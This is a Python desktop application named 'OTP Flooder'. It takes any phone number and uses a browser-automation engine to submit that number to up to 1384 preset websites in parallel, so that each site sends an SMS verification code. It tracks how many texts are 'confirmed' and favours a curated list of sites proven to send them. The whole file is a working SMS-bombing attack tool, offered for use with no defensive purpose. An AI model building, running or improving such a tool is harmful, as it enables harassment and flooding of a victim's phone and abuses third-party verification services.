#!/usr/bin/env python3
"""OTP Flooder — desktop app: any number, 1384 presets, live per-site evidence.

UI: phone field (any format: 15551234567, +15551234567, +44…), preset list with
live status, log pane. Engine: scripts/otp_fast.py (async Playwright).

Screenshots per site: logs/otp_batch/<site>/*.png
Results:             logs/otp_batch/app_results_<timestamp>.jsonl

Run:  python3 app/otp_app.py [--phone NUMBER]
Test: python3 app/otp_app.py --selftest
"""
import json
import os
import queue
import re
import signal
import subprocess
import sys
import threading
from datetime import datetime
from pathlib import Path

import tkinter as tk
from tkinter import ttk, messagebox

ROOT = Path(__file__).resolve().parent.parent
os.chdir(ROOT)  # engine uses repo-relative logs/ and config/ paths
sys.path.insert(0, str(ROOT / "scripts"))
import otp_batch as engine  # noqa: E402

VERIFIED_FILE = ROOT / "config" / "otp_verified.json"
WORKING_FILE = ROOT / "config" / "working_sms.json"


def verified_names() -> set[str]:
    """Names curated as reaching a real OTP screen, else empty."""
    try:
        names = json.loads(VERIFIED_FILE.read_text())
        if isinstance(names, list):
            return set(names)
    except (FileNotFoundError, json.JSONDecodeError, OSError):
        pass
    return set()


def load_presets(names: set[str]):
    """All presets, verified (OTP-screen tested) ones first."""
    verified = [s for s in engine.SITES if s[0] in names]
    rest = [s for s in engine.SITES if s[0] not in names]
    return verified + rest


def working_presets():
    """Only the proven SMS senders from config/working_sms.json.

    Falls back to engine.SITES for the URL when the entry has none, so names
    outside the curated pool (e.g. razorpay.com) still load.
    """
    try:
        data = json.loads(WORKING_FILE.read_text())
    except (FileNotFoundError, json.JSONDecodeError, OSError):
        return []
    urls = {n: u for n, u in engine.SITES}
    out, seen = [], set()
    for item in data:
        name = item.get("name") if isinstance(item, dict) else str(item)
        if not name or name in seen:
            continue
        url = (item.get("url") if isinstance(item, dict) else "") or urls.get(name, "")
        if not url:
            continue
        seen.add(name)
        out.append((name, url))
    return out

FAST_ENGINE = ROOT / "scripts" / "otp_fast.py"

# Palette: one strong accent, intentional dark treatment.
BG = "#0f1115"
PANEL = "#171a21"
HEAD = "#20242d"
FG = "#e8e8ea"
MUTED = "#8b8f98"
ACCENT = "#e11d48"
OK = "#22c55e"
WARN = "#f59e0b"
ERR = "#ef4444"

OK_STATUSES = {"OTP", "otp_after_entry", "otp_already"}
STATUS_COLOR = {
    "OTP": OK,
    "otp_after_entry": OK,
    "otp_already": OK,
    "submitted_no_otp": WARN,
    "fill_failed": ERR,
    "error": ERR,
}
STATUS_LABEL = {
    "waiting": "waiting",
    "running": "running…",
    "OTP": "SMS SENT",
    "otp_after_entry": "SMS SENT",
    "otp_already": "OTP screen",
    "submitted_no_otp": "submitted, no OTP",
    "no_phone_field": "no phone field",
    "fill_failed": "fill failed",
    "error": "error",
}


class App:
    def __init__(self, root: tk.Tk, initial_phone: str = "",
                 working_only: bool = False):
        self.root = root
        self.q: queue.Queue = queue.Queue()
        self.worker: threading.Thread | None = None
        self.stop_event = threading.Event()
        self.results_path: Path | None = None
        self.proc: subprocess.Popen | None = None
        self.idx_of: dict[str, int] = {}
        self.otp_count = 0
        self.done_count = 0
        self.working_only = working_only
        if working_only:
            presets = working_presets()
            self.verified = {n for n, _ in presets}
            self.sites = presets
            self.verified_n = len(presets)
            self.n_sites = len(presets)
        else:
            self.verified = verified_names()
            self.sites = load_presets(self.verified)
            self.verified_n = sum(1 for s in self.sites if s[0] in self.verified)
            self.n_sites = self.verified_n or len(self.sites)
        self.delay = 0.0
        self.parallel = 10
        self._build(initial_phone)
        self.root.after(120, self._drain)

    # ---------------------------------------------------------------- layout
    def _build(self, initial_phone: str) -> None:
        self.root.title("OTP Flooder — phone verification")
        self.root.geometry("1060x700")
        self.root.configure(bg=BG)
        style = ttk.Style(self.root)
        try:
            style.theme_use("clam")
        except tk.TclError:
            pass
        style.configure("TFrame", background=BG)
        style.configure("TLabel", background=BG, foreground=FG)
        style.configure("Muted.TLabel", background=BG, foreground=MUTED)
        style.configure("Title.TLabel", font=("DejaVu Sans", 17, "bold"))
        style.configure("TButton", padding=(14, 6))
        style.configure("Accent.TButton", background=ACCENT, foreground="#ffffff")
        style.map("Accent.TButton",
                  background=[("active", "#be123c"), ("disabled", "#3a3f4a")])
        style.configure("Treeview", background=PANEL, fieldbackground=PANEL,
                        foreground=FG, rowheight=24, borderwidth=0)
        style.configure("Treeview.Heading", background=HEAD, foreground=FG,
                        relief="flat")
        style.map("Treeview", background=[("selected", "#2b3140")])

        top = ttk.Frame(self.root, padding=(18, 14, 18, 8))
        top.pack(fill="x")
        ttk.Label(top, text="OTP Flooder", style="Title.TLabel").pack(anchor="w")
        sub = (f"Working-only · {len(self.sites)} verified SMS senders "
               f"· per-site evidence"
               if self.working_only else
               (f"Any number · {self.verified_n} verified SMS sites "
                f"first · {len(self.sites)} presets loaded · per-site evidence"
                if self.verified_n else
                f"Any number · {len(self.sites)} live presets · per-site OTP evidence"))
        ttk.Label(top, style="Muted.TLabel", text=sub).pack(anchor="w")

        ctl = ttk.Frame(self.root, padding=(18, 6))
        ctl.pack(fill="x")
        ttk.Label(ctl, text="Phone number").pack(side="left")
        self.phone_var = tk.StringVar(value=initial_phone)
        self.phone_var.trace_add("write", lambda *_: self._update_hint())
        entry = tk.Entry(ctl, textvariable=self.phone_var, width=22,
                         bg=HEAD, fg=FG, insertbackground=FG, relief="flat",
                         font=("DejaVu Sans Mono", 12))
        entry.pack(side="left", padx=(8, 14), ipady=4)
        entry.focus_set()

        ttk.Label(ctl, text="Stagger (s)").pack(side="left")
        self.delay_var = tk.StringVar(value="0")
        tk.Entry(ctl, textvariable=self.delay_var, width=4, bg=HEAD, fg=FG,
                 insertbackground=FG, relief="flat",
                 font=("DejaVu Sans Mono", 12)).pack(side="left", padx=(6, 12),
                                                     ipady=4)

        ttk.Label(ctl, text="Parallel").pack(side="left")
        self.parallel_var = tk.StringVar(value="10")
        tk.Entry(ctl, textvariable=self.parallel_var, width=4, bg=HEAD, fg=FG,
                 insertbackground=FG, relief="flat",
                 font=("DejaVu Sans Mono", 12)).pack(side="left", padx=(6, 12),
                                                     ipady=4)

        ttk.Label(ctl, text="Sites").pack(side="left")
        self.sites_var = tk.StringVar(value=str(self.n_sites))
        tk.Entry(ctl, textvariable=self.sites_var, width=5, bg=HEAD, fg=FG,
                 insertbackground=FG, relief="flat",
                 font=("DejaVu Sans Mono", 12)).pack(side="left", padx=(6, 14),
                                                     ipady=4)

        self.hint = ttk.Label(ctl, style="Muted.TLabel", text="")
        self.hint.pack(side="left", padx=(0, 12))
        self.start_btn = ttk.Button(ctl, text="Send SMS",
                                    style="Accent.TButton", command=self.start)
        self.start_btn.pack(side="right")
        self.stop_btn = ttk.Button(ctl, text="Stop", command=self.stop,
                                   state="disabled")
        self.stop_btn.pack(side="right", padx=(0, 8))

        self.progress = ttk.Label(self.root, style="Muted.TLabel",
                                  text=f"0 / {self.n_sites} sites · 0 SMS confirmed")
        self.progress.pack(anchor="w", padx=18, pady=(2, 6))
        self._update_hint()

        mid = ttk.Frame(self.root, padding=(18, 0))
        mid.pack(fill="both", expand=True)
        cols = ("idx", "site", "status", "detail")
        self.tree = ttk.Treeview(mid, columns=cols, show="headings",
                                 selectmode="browse")
        heads = (("idx", "#", 46), ("site", "Site", 150),
                 ("status", "Status", 150), ("detail", "Detail", 640))
        for key, text, w in heads:
            self.tree.heading(key, text=text)
            self.tree.column(key, width=w, anchor="w", stretch=(key == "detail"))
        vsb = ttk.Scrollbar(mid, orient="vertical", command=self.tree.yview)
        self.tree.configure(yscrollcommand=vsb.set)
        self.tree.pack(side="left", fill="both", expand=True)
        vsb.pack(side="right", fill="y")
        for tag, colour in (("otp", OK), ("warn", WARN), ("err", ERR),
                            ("muted", MUTED)):
            self.tree.tag_configure(tag, foreground=colour)

        for i, (name, _url) in enumerate(self.sites, start=1):
            self.tree.insert("", "end", iid=str(i),
                             values=(f"{i:03d}", name, "waiting", ""))

        logf = ttk.Frame(self.root, padding=(18, 8, 18, 12))
        logf.pack(fill="x")
        self.log = tk.Text(logf, height=6, bg=PANEL, fg=MUTED, relief="flat",
                           insertbackground=FG, state="disabled",
                           font=("DejaVu Sans Mono", 9), wrap="none")
        self.log.pack(fill="x")

    # ------------------------------------------------------------- behaviour
    def _update_hint(self) -> None:
        raw = self.phone_var.get().strip()
        if not raw:
            self.hint.config(text="10 digits → US +1 · +1… auto-stripped")
            return
        digits = engine.national_number(raw)
        if len(digits) < 7:
            self.hint.config(text="needs ≥ 7 digits")
            return
        stripped = re.sub(r"[^\d]", "", raw)
        if stripped.startswith("1") and len(stripped) == 11 or len(digits) == 10:
            self.hint.config(text=f"will fill {digits} (US +1)")
        else:
            self.hint.config(
                text=f"will fill {digits} — set the site's country selector if not US")

    def _log(self, msg: str) -> None:
        self.log.config(state="normal")
        self.log.insert("end", msg + "\n")
        self.log.see("end")
        self.log.config(state="disabled")

    def start(self) -> None:
        if self.worker and self.worker.is_alive():
            return
        if not FAST_ENGINE.exists():
            messagebox.showerror("Missing engine",
                                 f"{FAST_ENGINE} not found")
            return
        raw = self.phone_var.get().strip()
        if len(engine.national_number(raw)) < 7:
            messagebox.showerror(
                "Invalid number",
                "Enter a phone number with at least 7 digits, e.g.\n"
                "+15551234567\n+447700900123")
            return
        try:
            delay = float(self.delay_var.get())
        except ValueError:
            messagebox.showerror("Invalid stagger",
                                 "Stagger must be seconds (0-120).")
            return
        delay = max(0.0, min(120.0, delay))
        try:
            parallel = int(self.parallel_var.get())
        except ValueError:
            messagebox.showerror("Invalid parallel count",
                                 "Parallel must be 1-24.")
            return
        parallel = max(1, min(24, parallel))
        try:
            n_sites = int(self.sites_var.get())
        except ValueError:
            messagebox.showerror("Invalid site count",
                                 f"Sites must be 1-{len(self.sites)}.")
            return
        n_sites = max(1, min(len(self.sites), n_sites))
        self.delay = delay
        self.parallel = parallel
        self.n_sites = n_sites
        self.idx_of = {s[0]: i for i, s in enumerate(self.sites, start=1)}
        self.stop_event = threading.Event()
        self.otp_count = 0
        self.done_count = 0
        self.results_path = engine.OUT / "results.jsonl"
        engine.OUT.mkdir(parents=True, exist_ok=True)
        for i in range(1, len(self.sites) + 1):
            if i <= n_sites:
                self.tree.item(str(i), values=(f"{i:03d}",
                                               self.sites[i - 1][0],
                                               "waiting", ""), tags=())
            else:
                self.tree.item(str(i), values=(f"{i:03d}",
                                               self.sites[i - 1][0],
                                               "not selected", ""),
                               tags=("muted",))
        self.log.config(state="normal")
        self.log.delete("1.0", "end")
        self.log.config(state="disabled")
        self._log(f"target {raw} -> fills {engine.national_number(raw)} "
                  f"| {n_sites} sites | {parallel} parallel "
                  f"| stagger {delay:g}s | results: {self.results_path}")
        self.progress.config(text=f"0 / {n_sites} sites · 0 SMS confirmed")
        self.start_btn.config(state="disabled")
        self.stop_btn.config(state="normal")
        self.worker = threading.Thread(target=self._run,
                                       args=(raw, delay, n_sites), daemon=True)
        self.worker.start()

    def stop(self) -> None:
        self.stop_event.set()
        self._log("stop requested — terminating runners…")
        self._terminate_runner()
        self.stop_btn.config(state="disabled")

    def _terminate_runner(self) -> None:
        """SIGTERM the whole runner process group (child + chromium)."""
        proc = self.proc
        if proc is None or proc.poll() is not None:
            return
        try:
            os.killpg(os.getpgid(proc.pid), signal.SIGTERM)
        except (ProcessLookupError, OSError):
            try:
                proc.terminate()
            except Exception:
                pass

    def _run(self, raw: str, delay: float, n_sites: int) -> None:
        """Run the concurrent async engine (scripts/otp_fast.py) as a
        subprocess and stream its per-site JSON lines into the UI."""
        names = ",".join(s[0] for s in self.sites[:n_sites])
        cmd = [sys.executable, str(ROOT / "scripts" / "otp_fast.py"), raw,
               "--sites", names, "--concurrency", str(self.parallel),
               "--stagger", str(delay)]
        try:
            self.proc = subprocess.Popen(
                cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT,
                text=True, bufsize=1, start_new_session=True)
            if self.stop_event.is_set():
                self._terminate_runner()  # Stop pressed before Popen
            for line in self.proc.stdout:
                if self.stop_event.is_set() and self.proc.poll() is None:
                    self._terminate_runner()
                    break
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                try:
                    r = json.loads(line)
                except json.JSONDecodeError:
                    self.q.put(("log", line[:120]))
                    continue
                name = r.get("name")
                if not name or name not in self.idx_of:
                    continue
                i = self.idx_of[name]
                detail = (r.get("error")
                          or r.get("page_text", "")[:90]).replace("\n", " ")
                self.q.put(("status", i, r.get("status", "error"), detail))
                self.q.put(("log", f"[{i:03d}] {name}: "
                                   f"{r.get('status')} ({r.get('ms', '?')}ms)"))
        except Exception as e:  # pragma: no cover - reported in UI
            self.q.put(("log", f"worker error: {type(e).__name__}: {e}"))
        finally:
            proc, self.proc = self.proc, None
            if proc is not None:
                try:
                    proc.wait()  # reap on every path, incl. exceptions
                except Exception:
                    pass
            self.q.put(("done",))

    def _drain(self) -> None:
        try:
            while True:
                ev = self.q.get_nowait()
                kind = ev[0]
                if kind == "status":
                    _, i, status, detail = ev
                    tag = ("otp" if status in OK_STATUSES
                           else "err" if status in ("error", "fill_failed")
                           else "warn" if status == "submitted_no_otp"
                           else "muted")
                    self.tree.item(str(i),
                                   values=(f"{i:03d}", self.sites[i - 1][0],
                                           STATUS_LABEL.get(status, status),
                                           detail or ""),
                                   tags=(tag,))
                    self.tree.see(str(i))
                    if status not in ("waiting", "running"):
                        self.done_count += 1
                        if status in OK_STATUSES:
                            self.otp_count += 1
                    self.progress.config(
                        text=f"{self.done_count} / {self.n_sites} sites · "
                             f"{self.otp_count} SMS confirmed")
                elif kind == "log":
                    self._log(ev[1])
                elif kind == "done":
                    self.start_btn.config(state="normal")
                    self.stop_btn.config(state="disabled")
                    self._log(f"finished — {self.otp_count} sites reached an OTP screen")
        except queue.Empty:
            pass
        self.root.after(120, self._drain)


def selftest() -> int:
    assert engine.national_number("15551234567") == "5551234567"
    assert engine.national_number("+1 555-123-4567") == "5551234567"
    assert engine.national_number("1 (555) 123-4567") == "5551234567"
    assert engine.national_number("+44 7700 900123") == "447700900123"
    assert engine.national_number("+91 98765 43210") == "919876543210"
    root = tk.Tk()
    app = App(root, initial_phone="+15551234567")
    root.update()
    assert len(app.tree.get_children()) == len(app.sites) >= 1
    assert app.delay_var.get() == "0"
    assert app.parallel_var.get() == "10"
    assert app.sites_var.get() == str(app.n_sites)
    assert app.n_sites <= len(app.sites)
    assert app.start_btn.cget("text") == "Send SMS"
    root.destroy()
    print(f"SELFTEST OK: normalization + {len(app.sites)} rows + "
          f"{app.n_sites} verified-first sites selected")
    return 0


def main() -> int:
    argv = sys.argv[1:]
    if "--selftest" in argv:
        return selftest()
    initial = ""
    if "--phone" in argv:
        j = argv.index("--phone")
        if j + 1 < len(argv):
            initial = argv[j + 1]
    root = tk.Tk()
    App(root, initial_phone=initial, working_only="--working-only" in argv)
    root.mainloop()
    return 0


if __name__ == "__main__":
    sys.exit(main())
